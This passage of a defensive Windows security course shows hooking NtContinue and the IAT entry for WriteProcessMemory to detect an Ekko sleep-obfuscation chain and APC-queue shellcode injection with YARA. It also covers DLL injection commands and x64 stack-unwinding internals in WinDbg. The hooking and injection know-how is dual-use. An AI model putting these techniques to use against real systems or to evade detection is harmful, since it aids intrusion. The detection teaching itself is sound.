Then, through the `HookedNtContinue` function, we intercept calls to `NtContinue`, extract the instruction pointer and key registers from the context, and attempt to resolve the symbol at the target address (`RIP`) using `SymFromAddr`. If successful, we log the symbol name and address with `OutputDebugStringA`; otherwise, we log the error. Finally, we call the original `NtContinue` to maintain the normal execution flow.

```cpp
NTSTATUS HookedNtContinue(
    PCONTEXT ContextRecord,
    BOOLEAN TestAlert
)
{
    std::call_once(symInitFlag, InitializeSymbols);

    DWORD64 address = ContextRecord->Rip;
    DWORD64 arg1 = ContextRecord->Rcx;
    DWORD64 arg2 = ContextRecord->Rdx;
    DWORD64 arg3 = ContextRecord->R8;
    DWORD64 arg4 = ContextRecord->R9;

    char symbolBuffer[sizeof(SYMBOL_INFO) + MAX_SYM_NAME * sizeof(TCHAR)] = { 0 };
    PSYMBOL_INFO symbol = (PSYMBOL_INFO)symbolBuffer;
    symbol->SizeOfStruct = sizeof(SYMBOL_INFO);
    symbol->MaxNameLen = MAX_SYM_NAME;

    DWORD64 displacement = 0;
    if (SymFromAddr(GetCurrentProcess(), address, &displacement, symbol))
    {
        char output[512];
        snprintf(output, sizeof(output), "%s (0x%llx)\n", symbol->Name, symbol->Address);
        OutputDebugStringA(output);
    }
    else
    {
        DWORD error = GetLastError();
        char output[256];
        snprintf(output, sizeof(output), "Failed to resolve symbol for address: 0x%llx, error: %lu\n",
            address, error);
        OutputDebugStringA(output);
    }

    return OriginalNtContinue(ContextRecord, TestAlert);
}
```

The `InstallHook` function retrieves the address of `NtContinue` from `ntdll.dll`, saves the original function pointer, and uses the Detours library to attach `HookedNtContinue` as a hook. It logs errors if any step fails and returns `TRUE` only if the hook installation succeeds.

```cpp
BOOL InstallHook()
{
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll)
    {
        OutputDebugStringA("Failed to get handle for ntdll.dll\n");
        return FALSE;
    }

    OriginalNtContinue = (PNtContinue)GetProcAddress(hNtdll, "NtContinue");
    if (!OriginalNtContinue)
    {
        OutputDebugStringA("Failed to get address for NtContinue\n");
        return FALSE;
    }

    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());
    DetourAttach(&(PVOID&)OriginalNtContinue, HookedNtContinue);

    if (DetourTransactionCommit() != NO_ERROR)
    {
        OutputDebugStringA("DetourTransactionCommit failed\n");
        return FALSE;
    }

    return TRUE;
}
```

On process attach, the DLL installs the hook by calling `InstallHook` and removes it on process detach with `RemoveHook`. It also disables thread library calls to avoid unnecessary thread notifications and prevent potential deadlocks during initialization.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hModule);
        InstallHook();
        break;

    case DLL_PROCESS_DETACH:
        RemoveHook();
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }

    return TRUE;
}
```

Once the DLL is compiled, `InjectDll.exe` is used to create a new instance of the process `Ekko_CFG_Bypass.exe`, into which `DefensiveDll.dll` will be injected:

```shell
C:\> InjectDll.exe /create /path C:\Low-Level-Detectability\Compiled\Ekko_CFG_Bypass.exe /dllpath C:\Low-Level-Detectability\Compiled\DefensiveDll.dll
[+] Created process with new console (PID: 10396)
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] DLL injected successfully
```

And we observe in `DebugView++` all the functions contained in the ROP chain that the evasive tool executes through `NtContinue`.

```text
13	4.395062	3520	Ekko_CFG_Bypass.exe	SetEvent (0x7ffde0205200)
14	4.467907	3520	Ekko_CFG_Bypass.exe	RtlUserThreadStart (0x7ffde1022680)
15	4.563520	3520	Ekko_CFG_Bypass.exe	<process started at 14:59:09.219 has terminated with 0xc000013a (EXCEPTION_CONTROL_C_EXIT)>
16	5.752140	6668	Ekko_CFG_Bypass.exe	SystemFunction032 (0x7ffdddf9a7c0)
17	5.752893	6668	Ekko_CFG_Bypass.exe	VirtualProtect (0x7ffde01fc3f0)
18	5.752978	6668	Ekko_CFG_Bypass.exe	SetEvent (0x7ffde0205200)
19	5.924589	6668	Ekko_CFG_Bypass.exe	VirtualProtect (0x7ffde01fc3f0)
20	6.019549	6668	Ekko_CFG_Bypass.exe	SystemFunction032 (0x7ffdddf9a7c0)
21	6.128929	6668	Ekko_CFG_Bypass.exe	WaitForSingleObject (0x7ffde0205250)
22	10.133101	6668	Ekko_CFG_Bypass.exe	SystemFunction032 (0x7ffdddf9a7c0)
23	10.133848	6668	Ekko_CFG_Bypass.exe	VirtualProtect (0x7ffde01fc3f0)
24	10.133975	6668	Ekko_CFG_Bypass.exe	SetEvent (0x7ffde0205200)
25	10.309503	6668	Ekko_CFG_Bypass.exe	VirtualProtect (0x7ffde01fc3f0)
26	10.407356	6668	Ekko_CFG_Bypass.exe	SystemFunction032 (0x7ffdddf9a7c0)
27	10.501889	6668	Ekko_CFG_Bypass.exe	WaitForSingleObject (0x7ffde0205250)
```

![Command Prompt shows DLL injection into Ekko_CFG_Bypass.exe with successful loading. DebugView++ logs functions like SystemFunction032, VirtualProtect, and WaitForSingleObject for process 6888.](images/module-311-032.png)


# Import Address Table (IAT) Hooking

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **ImportHook Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifact\ImportHook.dll`
- **ImportHook.dll**: `C:\Low-Level-Detectability\Compiled\ImportHook.dll`
- **ApcQueueInject.exe**: `C:\Low-Level-Detectability\Compiled\ApcQueueInject.exe`
- **Patcher.exe**: `C:\Low-Level-Detectability\Challenges\Patcher.exe`

---

On Windows, each executable object is backed by a PE-format image that includes a list of imported functions used during execution, as previously observed with WinDbg, grouped within an Import Address Table (IAT). IAT hooking involves replacing the addresses of these imported functions with custom ones, such as those provided by an injected DLL. These custom functions can intercept calls to APIs like `VirtualAlloc`, `VirtualProtect`, or `WriteProcessMemory`. This technique does not alter the original function code or use `jmp` instructions; it simply replaces import addresses, making it more discreet.

Let us examine how to intercept and inspect `WriteProcessMemory` parameters through IAT hooking, similar to our earlier approach with inline hooking, but this time by modifying the IAT.

---
## Hooking WriteProcessMemory 

Our goal here is to walk through the import table, locate the address corresponding to [`WriteProcessMemory`](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory), and overwrite it with the address of our custom function, `HookedWriteProcessMemory`.

Here, we aim to detect the artifact `ApcQueueInject.exe`, which performs code injection using the Early Bird APC Queue Injection technique ([T1055.004](https://attack.mitre.org/techniques/T1055/004/)).
The `HookedWriteProcessMemory` function will have a simple body: it analyzes the buffer passed to `WriteProcessMemory` using the `ScanMemoryBuffer` function exported by `yaradll.dll` before calling the execution original WriteProcessMemory function, whose address will be saved in the `OriginalWriteProcessMemory` function pointer. The hook function will follow the same signature as `WriteProcessMemory`, using the same parameter types. The Visual Studio solution `ImportHook` contains all the code demonstrated here.

```cpp
__declspec(dllexport) BOOL HookedWriteProcessMemory(
    HANDLE  hProcess,
    LPVOID  lpBaseAddress,
    LPCVOID lpBuffer,
    SIZE_T  nSize,
    SIZE_T* lpNumberOfBytesWritten
) {

    ScanMemoryBuffer((unsigned char*)lpBuffer, nSize);

    return OriginalWriteProcessMemory(hProcess, lpBaseAddress, lpBuffer, nSize, lpNumberOfBytesWritten);
}
```

The following function will later help replace an entry within the IAT with a target function pointer. It temporarily changes the memory protection to allow `writing`, updates the pointer, and then restores the original protection.

```cpp
void HookIatTableEntry(PVOID* origin, PVOID target) {
    DWORD oldProtect = 0;

    if (!VirtualProtect(origin, sizeof(PVOID), PAGE_READWRITE, &oldProtect)) {
        exit(1);
    }

    *origin = target;

    if (!VirtualProtect(origin, sizeof(PVOID), oldProtect, &oldProtect)) {
        exit(1);
    }
}
```

This function parses the Import Address Table (IAT) of the current module to list imported DLLs and their functions. When it finds `WriteProcessMemory`, it hooks the function by replacing its IAT entry with a custom implementation using `hookIatTableEntry`. Debug messages are sent via `OutputDebugStringA`.

To parse each function in the IAT, the function follows the same approach we previously used with WinDbg: `HookTargetImports` starts by retrieving the base address of the current module using `GetModuleHandle(NULL)` and locates the import table using `ImageDirectoryEntryToDataEx`. The function then iterates through each Import Descriptor in the table, extracting the name of each imported DLL and logging it to the debug output. For each DLL, it processes the corresponding thunks (`OriginalFirstThunk` for import names and `FirstThunk` for function addresses), checking each function entry. If a function is imported by name (not by ordinal), it logs the function name and address. When it finds `WriteProcessMemory`, it logs a message and replaces the function's address in the IAT with a custom `HookedWriteProcessMemory` function using `HookIatTableEntry`, effectively redirecting calls to `WriteProcessMemory` to the hooked version. The function continues until all import entries are processed.

```cpp
void HookTargetImports() {
    HMODULE baseAddress = GetModuleHandle(NULL);
    ULONG size;

    PIMAGE_IMPORT_DESCRIPTOR importTbl = (PIMAGE_IMPORT_DESCRIPTOR)
        ImageDirectoryEntryToDataEx(baseAddress, TRUE, IMAGE_DIRECTORY_ENTRY_IMPORT, &size, NULL);

    char buffer[512];

    while (importTbl->OriginalFirstThunk != 0) {
        const char* dllName = (const char*)((BYTE*)baseAddress + importTbl->Name);
        snprintf(buffer, sizeof(buffer), "\nImported DLL: %s\n", dllName);
        OutputDebugStringA(buffer);

        PIMAGE_THUNK_DATA pThunk = (PIMAGE_THUNK_DATA)((BYTE*)baseAddress + importTbl->OriginalFirstThunk);
        PIMAGE_THUNK_DATA pFunc = (PIMAGE_THUNK_DATA)((BYTE*)baseAddress + importTbl->FirstThunk);

        while (pThunk->u1.AddressOfData != 0) {
            if (!(pThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG)) {
                PIMAGE_IMPORT_BY_NAME pImport = (PIMAGE_IMPORT_BY_NAME)((BYTE*)baseAddress + pThunk->u1.AddressOfData);
                snprintf(buffer, sizeof(buffer), "\tFunction: %s at %p\n", pImport->Name, (PVOID)pFunc->u1.Function);
                OutputDebugStringA(buffer);

                if (!strcmp(pImport->Name, "WriteProcessMemory")) {
                    OutputDebugStringA("\t\tWriteProcessMemory found! Hooking it...\n");
                    HookIatTableEntry((PVOID*)&pFunc->u1.Function, (PVOID)HookedWriteProcessMemory);
                }
            }
            pThunk++;
            pFunc++;
        }

        importTbl++;
    }
}
```

The `DllMain` entry point simply resolves the address of `ScanMemoryBuffer` from `yaradll.dll` (which must be loaded before `ImportHook.dll`) and installs a hook on the Import Address Table of `powershell.exe` to redirect the execution flow of `WriteProcessMemory`.

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:

        hYara = GetModuleHandleA("yaradll.dll");
        if (!hYara) {
            return FALSE;
        }

        ScanMemoryBuffer = (YaraScanBufferFn)GetProcAddress(hYara, "ScanMemoryBuffer");
        if (!ScanMemoryBuffer) {
            return FALSE;
        }

        HookTargetImports();

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

Once the DLL is compiled, we use `InjectDll.exe` to inject it into a newly created `ApcQueueInject.exe` process, which uses `WriteProcessMemory` to inject its shellcode into the legitimate process it spawns.

```shell
C:\>InjectDll.exe /create /path C:\Low-Level-Detectability\Compiled\ApcQueueInject.exe /dllpath C:\Low-Level-Detectability\Compiled\ImportHook.dll /yara

[+] Created process with new console (PID: 8096)
[*] Injecting libcrypto...
[+] DLL successfully loaded
[*] Injecting yaradll...
[+] DLL successfully loaded
[*] Injecting main DLL...
[+] DLL successfully loaded
[+] DLL injected successfully
```

As soon as it is loaded, the DLL displays all the imported DLLs on the debug console, along with the functions imported from each of them.

![Command Prompt shows DLL injection into ApcQueueInject.exe with successful loading. DebugView++ logs imported DLL KERNEL32.dll and functions like WriteProcessMemory, ResumeThread, and VirtualAllocEx for process 4300.](images/module-311-034.png)

When a key is pressed to resume the execution of `ApcQueueInject.exe`, the shellcode is immediately detected via the `WriteProcessMemory` hook, and details about the involved YARA rules are immediately displayed.

![DebugView++ logs showing YARA rule matches for ApcQueueInject.exe. Includes details like timestamp, threat name "Windows_Trojan_Metasploit," severity, and scan context. Descriptions identify API address lookup and 64-bit API hashing functions used by Metasploit.](images/module-311-033.png)

```text
=================== YARA Rule Match ==================
Timestamp: 2025-07-21 08:48:56
Rule: Windows_Trojan_Metasploit_c9773203
Namespace: default
Author: Elastic Security
Rule ID: c9773203-6d1e-4246-a1e0-314217e0207a
Fingerprint: afde93eeb14b4d0c182f475a22430f101394938868741ffa06445e478b6ece36
creation_date: 2021-04-07
last_modified: 2021-08-23
Description: Identifies the 64 bit API hashing function used by Metasploit. This has been re-used by many other malware families.
threat_name: Windows.Trojan.Metasploit
Reference: https://github.com/rapid7/metasploit-framework/blob/04e8752b9b74cbaad7cb0ea6129c90e3172580a2/external/source/shellcode/windows/x64/src/block/block_api.asm
severity: 10
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows

=================== YARA Rule Match ==================
Timestamp: 2025-07-21 08:48:56
Rule: Windows_Trojan_Metasploit_91bc5d7d
Namespace: default
Author: Elastic Security
Rule ID: 91bc5d7d-31e3-4c02-82b3-a685194981f3
Fingerprint: 8848a3de66a25dd98278761a7953f31b7995e48621dec258f3d92bd91a4a3aa3
creation_date: 2021-08-02
last_modified: 2021-10-04
threat_name: Windows.Trojan.Metasploit
reference_sample: 0dd993ff3917dc56ef02324375165f0d66506c5a9b9548eda57c58e041030987
severity: 100
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows
```

We can also choose to launch `ApcQueueInject.exe` from WinDbg and attach the DLL afterward using the `/run` and `/pid` options. The PID of `ApcQueueInject.exe` appears in the WinDbg's title bar.

![Command Prompt shows DLL injection into ApcQueueInject.exe with successful loading. System Informer displays process details for ApcQueueInject.exe. Imported DLLs and functions are listed, including api-ms-win-crt-heap-l1-1-0.dll and api-ms-win-crt-math-l1-1-0.dll.](images/module-311-035.png)

Once the DLL is loaded, we can list the imports of the `ApcQueueInject` module and confirm that the address for `WriteProcessMemory` has been replaced with the address of our own function.

```shell
0:001> !dh -i ApcQueueInject
  _IMAGE_IMPORT_DESCRIPTOR 00007ff684663cd8
  
  		<SNIP>
  
         00007FFC9A251080  668 WriteProcessMemory
  
 		<SNIP>

0:001> u 00007FFC9A251080 L1
ImportHook!HookedWriteProcessMemory [C:\Low-Level-Detectability\Defensive-Artifacts\ImportHook\src\dllmain.cpp @ 27]:
00007ffc`9a251080 48895c2408      mov     qword ptr [rsp+8],rbx
```


# Call Stack & Unwinding Internals

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **Win32Hook Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\Win32Hook`
- **Win32Hook.dll**: `C:\Low-Level-Detectability\Compiled\Win32Hook.dll`
- **LocalDropper.exe**: `C:\Low-Level-Detectability\Compiled\LocalDropper.exe`

---
## x64 Windows Calling Convention

A multi-threaded process contains several threads, each executing its own sequence of tasks. Every thread maintains a call stack that tracks the order of function calls in a Last In, First Out (`LIFO`) manner, while also storing local variables and function arguments. On 64-bit Windows, this stack follows a defined calling convention.

#### Parameters passing

The [x64 Windows calling convention](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170) specifies that the first four integer parameters of a function are passed through the registers `RCX`, `RDX`, `R8`, and `R9`. For floating-point parameters, the first four are passed in the SIMD registers `XMM0`, `XMM1`, `XMM2`, and `XMM3`. Although floating-point parameters are not covered in this module, it is important to be aware of their existence.

| Parameter type | Fifth and Higher | Fourth Parameter | Third Parameter | Second Parameter | First Parameter (Leftmost) |
| -------------- | ---------------- | ---------------- | --------------- | ---------------- | -------------------------- |
| Floating-point | Stack            | XMM3             | XMM2            | XMM1             | XMM0                       |
| Integer        | Stack            | R9               | R8              | RDX              | RCX                        |

For example, consider the following C function:

```c
int multiply_and_add(int a, int b, int c, int d, int e, int f) {
    return a * b + c * d + e + f;
}
```

When this function is called, the first four integer parameters, `a`, `b`, `c`, and `d` are passed in registers `RCX`, `RDX`, `R8`, and `R9`, respectively. The fifth parameter, `e`, and the sixth parameter, `f`, are passed on the stack, as are any additional parameters beyond the fourth. 

The following diagram shows the layout of the call stack for a called function according to the Windows x64 calling convention:

![Diagram of a call stack layout for a called function. Shows stack addresses from higher to lower: RSP+0x38 to RSP-0x8. Includes arguments, shadow space, return address, and local variables. Describes stack space for parameters and shadow space requirements.](images/module-311-036.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">It is important to note that a thread's call stack grows from higher memory addresses toward lower memory addresses.</p>
    </div>
</div>

#### Non-volatile, volatile registers, leafs & non-leafs

Within this convention, certain registers are designated as `non-volatile`, meaning their values must be preserved across function calls. These include `RBX`, `RBP`, `RDI`, `RSI`, `RSP`, and `R12` through `R15`. In contrast, volatile registers such as `RAX`, `RCX`, `RDX`, `R8`, `R9`, `R10`, and `R11` can be freely modified by called functions without the need to save and restore their original values.

- `Leaf functions` are subroutines that do not call other functions.

- `Non-leaf functions`, on the other hand, invoke one or more functions within their body. This requires extra stack management to handle return addresses and parameters, resulting in additional overhead during execution.

When a non-leaf function uses any non-volatile registers, it must save their current values at the beginning of the function (the prologue) and restore them before returning (the epilogue). These functions also usually allocate a section of the stack known as the `shadow space` or `home space` to store arguments for the functions they call. This allocation is necessary even when parameters are passed via registers, ensuring proper stack alignment and compliance with the calling convention. This space is always 32 bytes in size.

We can disassemble the `CreatePseudoConsoleAsUser` function using the `u` command in WinDbg. In the example below, the prologue of `CreatePseudoConsoleAsUser` shows saving non-volatile registers onto the stack and pushing them to preserve their values. 

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code>L0n128</code> specifies that 128 lines should be displayed, which corresponds to the total number of instructions in the function.</p>
    </div>
</div>

```shell
0:006> u KERNELBASE!CreatePseudoConsoleAsUser L0n128

KERNELBASE!CreatePseudoConsoleAsUser:
00007ffc`a4feed60 48895c2408      mov     qword ptr [rsp+8],rbx       ; Save RBX
00007ffc`a4feed65 4889742410      mov     qword ptr [rsp+10h],rsi     ; Save RSI
00007ffc`a4feed6a 48897c2418      mov     qword ptr [rsp+18h],rdi     ; Save RDI
00007ffc`a4feed6f 55              push    rbp                        ; Save RBP
00007ffc`a4feed70 4154            push    r12                        ; Save R12
00007ffc`a4feed72 4155            push    r13                        ; Save R13
00007ffc`a4feed74 4156            push    r14                        ; Save R14
00007ffc`a4feed76 4157            push    r15                        ; Save R15
00007ffc`a4feed78 488bec          mov     rbp,rsp                    ; Establish stack frame
00007ffc`a4feed7b 4883ec50        sub     rsp,50h                    ; Allocate shadow space and local variables
```

Later, in the epilogue, the function restores these registers from the stack and cleans up the stack frame before returning:

```shell
00007ffc`a4feef2f 498b5b30        mov     rbx,qword ptr [r11+30h]   ; Restore RBX
00007ffc`a4feef33 498b7338        mov     rsi,qword ptr [r11+38h]   ; Restore RSI
00007ffc`a4feef37 498b7b40        mov     rdi,qword ptr [r11+40h]   ; Restore RDI
00007ffc`a4feef3b 498be3          mov     rsp,r11                    ; Restore stack pointer
00007ffc`a4feef3e 415f            pop     r15                       ; Restore R15
00007ffc`a4feef40 415e            pop     r14                       ; Restore R14
00007ffc`a4feef42 415d            pop     r13                       ; Restore R13
00007ffc`a4feef44 415c            pop     r12                       ; Restore R12
00007ffc`a4feef46 5d              pop     rbp                       ; Restore RBP
00007ffc`a4feef47 c3              ret                              ; Return from function
```

This sequence exemplifies the standard practice for non-leaf functions to preserve the state of non-volatile registers.

---
## Inspecting a Thread's Call Stack

The call stack is essential for analyzing low-level detectability because it allows us to trace the addresses and parameters of function calls across all threads in a process. This makes it possible to identify malicious patterns, such as `suspicious chains of function calls` or other abnormal behavior.

To visualize the stack of a process thread, you can open it in WinDbg, set a breakpoint on a specific function like `VirtualAlloc` using the `bp` command, and then resume execution with the `g` command. When the program calls `VirtualAlloc`, the breakpoint will be triggered, halting execution and transferring control to the debugger.

```shell
0:004> bp KERNELBASE!VirtualAlloc

0:004> g
Breakpoint 0 hit
KERNELBASE!VirtualAlloc:
00007ffb`1f1e1ef0 4883ec38        sub     rsp,38h
```

Once the breakpoint is reached, the program stops, allowing us to debug it.

We can then list the active threads of our process using the `~` command. The command also allows us to retrieve the address of the Thread Environment Block (TEB) for each thread. In the following example, there are four threads with thread IDs `0x1138`, `0xc14`, `0x47e8`, and `0x448c`.

```shell
0:000> ~
.  0  Id: 72d8.1138 Suspend: 1 Teb: 0000005b`a760a000 Unfrozen
   1  Id: 72d8.c14 Suspend: 1 Teb: 0000005b`a760c000 Unfrozen
   2  Id: 72d8.47e8 Suspend: 1 Teb: 0000005b`a760e000 Unfrozen
   3  Id: 72d8.448c Suspend: 1 Teb: 0000005b`a7610000 Unfrozen
```

We can switch to a specific thread by specifying its `ID` and visualize its call stack as follows. Here, we are switching to the first thread, whose ID is `0`.

```shell
0:000> ~0s

KERNELBASE!VirtualAlloc:
00007ffb`1f1e1ef0 4883ec38        sub     rsp,38h
```

We can also display only the 3 last-in frames of the stack as follows:

```shell
0:000> k L3
 # Child-SP          RetAddr               Call Site
00 0000005b`a750f3f8 00007ff7`e9a85567     KERNELBASE!VirtualAlloc
01 0000005b`a750f400 00007ff7`e9a862a9     MyProgram!main+0x207 
02 0000005b`a750f810 00007ff7`e9a8614e     MyProgram!invoke_main+0x39 
```

We can also get the stack pointer (`RSP`) for each frame with the `kv` command:

```shell
0:000> kv L1
 # Child-SP          RetAddr               : Args to Child                                                           : Call Site
00 0000005b`a750f3f8 00007ff7`e9a85567     : 00007ff7`e9a8f4b4 00000000`000000d5 00000000`fffffd7f 0000005b`a750f1b0 : KERNELBASE!VirtualAlloc
```

`RSP` points to the return address of the last function pushed onto the stack. This can be confirmed by resolving the value pointed to by `RSP` using `poi()`.

```shell
0:000> ? poi(@rsp)
Evaluate expression: 140702753772903 = 00007ff7`e9a85567  -> Return address of the last frame
```

Processes monitoring tools, such as [System Informer](https://systeminformer.com/), also allows us to see each active thread within a process and their current stack trace.

![Properties window for svchost.exe showing threads. Thread 3720 stack trace includes functions like ntdll.dll!NtWaitForMultipleObjects and KernelBase.dll!WaitForMultipleObjectsEx.](images/module-311-037.png)

The space reserved for a thread's call stack is defined by the `StackBase` and `StackLimit` members of its Thread Information Block (TIB), which is an internal member of the Thread Environment Block (TEB). Naturally, `StackBase` is higher than `StackLimit`, as the stack grows from higher addresses to lower addresses.

```shell
0:006> ~
<SNIP>
   3  Id: 2518.2628 Suspend: 1 Teb: 000000a5`2bf28000 Unfrozen

0:006> dt _NT_TIB 000000a5`2bf28000 StackBase
combase!_NT_TIB
   +0x008 StackBase : 0x000000a5`2c180000 Void

0:006> dt _NT_TIB 000000a5`2bf28000 StackLimit
combase!_NT_TIB
   +0x010 StackLimit : 0x000000a5`2c16f000 Void

```

---
## Call Stack Unwinding Internals

Unwinding or Reconstructing the call stack is primarily useful for analysis or debugging purposes. Rebuilding the call stack at the moment a specific function is called provides valuable context about the origin of the call, such as whether it originates from illegitimately injected code. It can also help identify a specific call pattern associated with a known TTP. Let’s take a look at how WinDbg is able to reconstruct the x64 call stack and what information it relies on to rebuild the stack at the exact moment a particular function is called.

The command `~*k` displays the call stacks of all threads in a process at once. In this example, it is used with the `powershell.exe` process:

```shell
0:016> ~*k

   0  Id: 24e8.1e18 Suspend: 1 Teb: 0000007c`fc23b000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 0000007c`fc5ffa58 00007fff`43d82e17     ntdll!NtWaitForWorkViaWorkerFactory+0x14
01 0000007c`fc5ffa60 00007fff`42a47614     ntdll!TppWorkerThread+0x2f7
02 0000007c`fc5ffd60 00007fff`43d826a1     KERNEL32!BaseThreadInitThunk+0x14
03 0000007c`fc5ffd90 00000000`00000000     ntdll!RtlUserThreadStart+0x21

   1  Id: 24e8.74 Suspend: 1 Teb: 0000007c`fc23d000 Unfrozen
 # Child-SP          RetAddr               Call Site
00 0000007c`fc67f618 00007fff`41511b40     ntdll!NtWaitForMultipleObjects+0x14
01 0000007c`fc67f620 00007fff`41ec30f6     KERNELBASE!WaitForMultipleObjectsEx+0xf0
02 0000007c`fc67f910 00007fff`41ec2f70     combase!WaitCoalesced+0xa6 [onecore\com\published\comutils\coalescedwait.cxx @ 70] 
03 0000007c`fc67fba0 00007fff`41ec2d80     combase!CROIDTable::WorkerThreadLoop+0x50 [onecore\com\combase\dcomrem\refcache.cxx @ 1682] 
04 0000007c`fc67fbf0 00007fff`41ec2d09     combase!CRpcThread::WorkerLoop+0x4c [onecore\com\combase\dcomrem\threads.cxx @ 283] 
05 0000007c`fc67fc50 00007fff`42a47614     combase!CRpcThreadCache::RpcWorkerThreadEntry+0x29 [onecore\com\combase\dcomrem\threads.cxx @ 77] 
06 0000007c`fc67fc80 00007fff`43d826a1     KERNEL32!BaseThreadInitThunk+0x14
07 0000007c`fc67fcb0 00000000`00000000     ntdll!RtlUserThreadStart+0x21

<SNIP>
```

Within a PE image, the `.pdata` section stores the [`exception-handling metadata`](https://www.leviathansecurity.com/blog/use-of-windows-exception-handling-metadata) for functions. It contains an array of [`RUNTIME_FUNCTION`](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-runtime_function) entries, each defining a range of code addresses and pointing to the function’s associated [`UNWIND_INFO`](https://learn.microsoft.com/en-us/cpp/build/exception-handling-x64?view=msvc-170#struct-unwind_info) that holds the information a program or debugger requires for unwinding tasks. This unwinding information is used at runtime, especially in x64 binaries, to manage structured exception handling and stack unwinding (e.g., during exceptions or stack tracing).

Here, we will analyze the entries of the `.pdata` section from the `kernel32.dll` module loaded in `powershell.exe`. To begin, we dump the headers of `kernel32.dll` and locate its sections.

```shell
0:021> !dh kernel32

File Type: DLL

   9A370 [    DF0C] address [size] of Export Directory
   A827C [     794] address [size] of Import Directory
   BD000 [     520] address [size] of Resource Directory
   B6000 [    5634] address [size] of Exception Directory
   B8C00 [    40A0] address [size] of Security Directory
   BE000 [     314] address [size] of Base Relocation Directory
   87B90 [      70] address [size] of Debug Directory
  
<SNIP>

SECTION HEADER #4
  .pdata name
    5634 virtual size
   B6000 virtual address
    5800 size of raw data
   B2800 file pointer to raw data
       0 file pointer to relocation table
       0 file pointer to line numbers
       0 number of relocations
       0 number of line numbers
40000040 flags
         Initialized Data
         (no align specified)
         Read Only
         
<SNIP>
```

The exception directory, whose data is stored in the `.pdata` section, is located at RVA `0xB6000`. Let's examine its content by dumping the memory using `dd`. The `.pdata` section contains an array of `IMAGE_RUNTIME_FUNCTION_ENTRY` entries (also known as `RUNTIME_FUNCTION`):

```shell
0:021> dd kernel32+0xB6000
00007ffd`e0296000  00001010 00001053 00093a08 00001114
00007ffd`e0296010  000011a7 00093a10 000011b0 0000123d
00007ffd`e0296020  00093a10 00001290 000013b4 00093a24
00007ffd`e0296030  000013b4 000013f0 00093a40 000013f0
00007ffd`e0296040  000017aa 00093a54 000017aa 000017b7
00007ffd`e0296050  00093a68 000017b7 00001cb2 00093a78
00007ffd`e0296060  00001cb2 00001d20 00093a90 00001d20
00007ffd`e0296070  00001f51 00093aa4 00001f51 00001f61
```

The members of this structure can be displayed using the `dt` command in WinDbg.

```shell
0:021> dt _IMAGE_RUNTIME_FUNCTION_ENTRY
combase!_IMAGE_RUNTIME_FUNCTION_ENTRY
   +0x000 BeginAddress     : Uint4B
   +0x004 EndAddress       : Uint4B
   +0x008 UnwindInfoAddress : Uint4B
   +0x008 UnwindData       : Uint4B
```

It holds the following members:

- `BeginAddress`: The RVA of the start of a function.

- `EndAddress`: The RVA of the end of the function (non-inclusive).

- `UnwindInfoAddress` / `UnwindData`: An RVA pointing to an `UNWIND_INFO` structure, which describes how to unwind the stack from this function during exception handling or stack walking.

The following command reads the first `IMAGE_RUNTIME_FUNCTION_ENTRY` entry from the `.pdata` section, which is located at RVA `0xB6000` relative to the base address of `kernel32.dll`:

```shell
0:021> dt _IMAGE_RUNTIME_FUNCTION_ENTRY kernel32+0xB6000
combase!_IMAGE_RUNTIME_FUNCTION_ENTRY
   +0x000 BeginAddress     : 0x1010
   +0x004 EndAddress       : 0x1053
   +0x008 UnwindInfoAddress : 0x93a08
   +0x008 UnwindData       : 0x93a08
```

By adding the function's RVA to the base address of `kernel32`, we locate the first function described in the `.pdata` section, i.e., `kernel32!RtlVirtualUnwindStub`. Likewise, adding the end RVA to `kernel32`'s base gives the function’s end address:

```shell
0:021> u kernel32+0x1010 L1
KERNEL32!RtlVirtualUnwindStub:
00007ffd`e01e1010 4c8bdc          mov     r11,rsp

0:021> u kernel32+0x1053-2 L1
KERNEL32!RtlVirtualUnwindStub+0x41:
00007ffd`e01e1051 c3              ret
```

Now, let's examine the function's unwind information:

```shell
0:021> dt _UNWIND_INFO kernel32+0x93a08
combase!_UNWIND_INFO
   +0x000 Version          : 0y001
   +0x000 Flags            : 0y00000 (0)
   +0x001 SizeOfProlog     : 0x7 ''
   +0x002 CountOfCodes     : 0x1 ''
   +0x003 FrameRegister    : 0y0000
   +0x003 FrameOffset      : 0y0000
   +0x004 UnwindCode       : [1] _UNWIND_CODE
```

